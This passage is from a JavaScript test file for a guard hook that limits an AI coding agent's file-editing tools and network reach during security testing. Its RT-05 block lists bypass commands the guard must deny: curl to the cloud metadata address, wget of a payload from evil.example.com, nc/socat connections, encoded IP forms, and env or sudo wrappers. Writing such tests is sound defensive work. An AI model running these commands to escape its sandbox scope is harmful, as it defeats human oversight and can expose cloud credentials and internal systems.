    assert.equal(guard.evaluateGuard('Write', { file_path: p, content: '{}' }, { cwd: ws, env }).allow, false, `RT-04: case-insensitive protect ${p}`);
  }
  for (const [tool, input] of [
    ['delete_file', { target_file: 'src/app.js' }],
    ['remove_file', { path: 'src/app.js' }],
    ['rename_file', { source_path: 'src/app.js', dest_path: 'security-audit/a.js' }],
    ['move_file', { from: 'src/app.js', to: 'security-audit/a.js' }],
    ['write_to_file', { TargetFile: 'src/app.js', CodeContent: 'x' }],
    ['replace_file_content', { TargetFile: 'src/app.js', ReplacementContent: 'x' }],
    ['multi_replace_file_content', { TargetFile: 'src/app.js', ReplacementChunks: [{ ReplacementContent: 'x' }] }],
  ]) {
    assert.equal(guard.evaluateGuard(tool, input, { cwd: ws, env }).allow, false, `RT-04: tool ${tool} must be blocked on src/app.js`);
  }

  // RT-05: DAST scope lock bypasses (quote splitting, unparseable URL, bare host/IP on curl/wget, decimal/hex/octal/IPv6, -L on loopback, inline script net calls, expanded binaries)
  for (const cmd of [
    "curl http:'//'evil.example.com/api",
    'curl "http://""evil.example.com/api"',
    'curl http://[::1:bad',
    'curl 169.254.169.254/latest/meta-data/',
    'wget evil.example.com/payload',
    'nmap 2852039166',
    'nmap 0xa9fea9fe',
    'nmap 0251.0376.0251.0376',
    'nmap 2001:db8::1',
    'curl -L http://127.0.0.1:3000/redirect',
    'curl --location http://localhost:3000/redirect',
    'python3 -c "import urllib.request; urllib.request.urlopen(\'http://169.254.169.254\')"',
    'node -e "fetch(\'https://evil.example.com\')"',
    'httpx -u https://evil.example.com',
    'feroxbuster -u https://evil.example.com',
    'dirsearch -u https://evil.example.com',
    'nc 10.0.0.5 80',
    'ncat evil.example.com 443',
    'socat - TCP:evil.example.com:80',
    'grpcurl evil.example.com:443 list',
    'curl [::ffff:169.254.169.254]',
    'nc ::ffff:169.254.169.254 80',
    'env curl evil.example.com',
    'env -i curl evil.example.com',
    'FOO=1 curl 169.254.169.254',
    'sudo -E nmap 10.0.0.1',
    'nohup curl evil.example.com',
    'curl --url=169.254.169.254',
  ]) {
    const r = guard.evaluateGuard('Bash', { command: cmd }, { cwd: ws, env });
    assert.equal(r.allow, false, `RT-05: DAST bypass must be blocked: ${cmd}`);
    assert.equal(r.kind, 'dast-scope');
  }

  // Cursor adapter forwards old_path/new_path/from/to for rename_file/move_file
  const mvDeny = cursorAdapter.runCursorEvent('preToolUse', {
    session_id: 'rt-mv',
    cwd: ws,
    tool_name: 'move_file',
    from: 'src/app.js',
    to: 'security-audit/moved.js',
  }, { ...env, TINFOIL_LEVEL: 'full' });
  assert.equal(mvDeny.exitCode, 2);
  assert.equal(mvDeny.output.permission, 'deny');

  // Loopback without -L remains allowed
  assert.equal(guard.evaluateGuard('Bash', { command: 'curl -s http://127.0.0.1:3000/health' }, { cwd: ws, env }).allow, true);
  assert.equal(guard.evaluateGuard('Bash', { command: 'httpx -u http://localhost:8080' }, { cwd: ws, env }).allow, true);

  // RT-08: hooks/guard.js fails closed on empty stdin!
  const emptyGuard = runHookCli('hooks/guard.js', '', env);
  assert.equal(emptyGuard.status, 0);
  assert.equal(JSON.parse(emptyGuard.stdout).hookSpecificOutput.permissionDecision, 'deny');
  assert.match(JSON.parse(emptyGuard.stdout).hookSpecificOutput.permissionDecisionReason, /empty or timed-out/i);
});
